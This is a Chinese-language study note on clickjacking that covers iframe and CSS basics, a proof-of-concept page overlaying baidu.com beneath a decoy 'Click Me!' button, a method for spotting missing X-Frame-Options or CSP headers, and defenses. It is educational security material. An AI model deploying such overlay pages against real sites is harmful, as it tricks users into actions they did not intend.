---
created: 2025-07-05T14:28
updated: 2026-12-05T23:26
---
# 前置知识

## HTML - iframe标签

HTML内联框架元素，表示嵌套的browsing context。它能够将另一个HTML页面嵌入到当前页面中。

```html
<iframe id="iframe" src="https://www.baidu.com"></iframe>
```

## CSS - 选择器和position、z-index、opacity属性

选择器
常见的选择器类型有三种：element{}（元素/类型选择器，不带任何符号）、.class{}（类选择器，带`.`符号）、#id{}（ID选择器，带`#`符号）

| 特征            |      | `element{}` (元素/类型选择器)                                | `.class{}` (类选择器)                                        | `#id{}` (ID 选择器)                                          |
| --------------- | ---- | ------------------------------------------------------------ | ------------------------------------------------------------ | ------------------------------------------------------------ |
| 选择对象        |      | 选中**所有**指定 HTML **标签类型**的元素。例如，`button` 会选中所有 `<button>` 标签。 `iframe` 会选中所有 `<iframe>` 标签。 | 选中**所有** `class` 属性值与选择器名称相同的元素。例如，`.button` 会选中所有 `class="button"` 的元素。 | 选中 HTML 文档中**唯一**一个 `id` 属性值与选择器名称相同的元素。例如，`#frame` 会选中 `id="frame"` 的元素。 |
| 唯一性要求      |      | 无                                                           | 无（一个类名可以应用于多个元素）                             | **要求唯一**（一个 ID 在同一文档中只能使用一次）             |
| 使用场景        |      | 为某种类型的所有元素设置**通用或默认**样式。<br />当你想为所有段落 (`p`)、所有链接 (`a`) 等设置统一风格时。 | 为**一组**具有相同功能或外观的元素设置样式，无论它们的标签类型是什么。<br />强调可重用性，一个元素可以有多个类。<br />这是**最常用**且**最灵活**的样式方式。 | 为网页中**某个特定、独一无二**的元素设置样式。<br />常用于定位特定的布局区块或 JavaScript 操作的目标元素。<br />尽管可以给多个元素相同 ID，但这**不符合 HTML 规范**，可能导致意外行为。 |
| 特异性（优先级) |      | **最低** (例如：`0,0,1`)                                     | **中等** (例如：`0,1,0`)                                     | **最高** (例如：`1,0,0`)。ID 样式通常会覆盖元素选择器和类选择器的冲突样式。 |

`pozition`属性（定位）

position: absolute; (绝对定位)：元素相对于其最近的已定位父元素（relative, absolute, fixed, sticky）进行定位。这是点击劫持中将 iframe 覆盖在任意位置的关键。
position: fixed; (固定定位)：元素**相对于浏览器窗口进行定位，不随滚动条滚动**。这常用于将诱导按钮固定在页面上的某个位置。
position: relative; (相对定位)：元素相对于其正常位置进行定位。虽然不直接用于 iframe 覆盖，但它通常作为绝对定位元素的参考点。

`z-index`属性（层级）

控制元素在垂直方向上的堆叠顺序(哪个元素在上面，哪个在下面)。在点击劫持中，iframe需要有更高的 z-index 值，才能确保它位于诱导按钮的上方，从而捕获用户的点击。

`opacity`属性（透明度）

控制元素的透明度，值从 0（完全透明）到 1（完全不透明）。点击劫持通常将其设置为 0。

```html
<!-- 控制不透明度的属性，兼容各大浏览器，核心是让 iframe 完全透明 -->
            filter: alpha(Opacity=0); /* 提供给IE浏览器8之前的 */
            -moz-opacity: 0; /* 提供给火狐浏览器的 */
            -webkit-opacity: 0; /* 提供给webkit内核的 */
            -khtml-opacity: 0; /* 提供给KHTML内核的 */
            -ms-filter: "progid:DXImageTransform.Microsoft.Alpha(Opacity=0)"; /* 提供给IE8之后的 */
            opacity: 0; /* 标准的 CSS3 不透明度属性 */
```

# 利用方式

## 点击劫持

### 原理

点击劫持（Click Jacking）是一种视觉上的欺骗手段，攻击者通过使用一个透明的iframe，覆盖在一个网页上，然后诱使用户在该页面上进行操作，通过调整iframe页面的位置，可以使得伪造的页面恰好和iframe里受害页面里一些功能重合（按钮），以达到窃取用户信息或者劫持用户操作的目的。

Clickjacking是仅此于XSS和CSRF的前端漏洞，因为需要诱使用户交互，攻击成本高，所以不被重视，但危害不容小觑，攻击效果见案例。

一个单机劫持示例 ，假设百度主页的搜索按钮存在单机劫持漏洞

```html
<!DOCTYPE html>
<html>
<head>
<title>单机劫持测试</title>
<style>

    #iframe {
        border: none;
        width: 100%;
        height: 100%;
        position: absolute;
        top: 0;
        left: 0;
    }

    /* 诱导用户点击的按钮样式 */
    .button {
        position: fixed;
        width: 108px;
        height: 44px;
        margin: 0 auto;
        left: 0;
        right: 0;
        display: block;
        top: 185px;
    } 
    
</style>
</head>
<body>

<iframe id="iframe" src="https://www.baidu.com"></iframe>
<input type="button" class="button" value="Click Me!" />
</body>
</html>
```

### 挖掘思路/漏洞点

漏洞挖掘思路较为简单，观察业务系统中重要操作，检查响应头里是否有X-FRAME头或CSP头，若不存在则尝试使用iframe包含此链接，若框架内能正常显示链接的内容，则存在点解劫持风险。

### 防御

1. X-Frame-Options，建议设置为DENY；
2. Content-Security-Policy:frame-ancestors 'self'或‘none’，不适用于Safari和IE；
3. js层面：使用iframe的sandbox属性，判断当前页面是否被其他页面嵌套。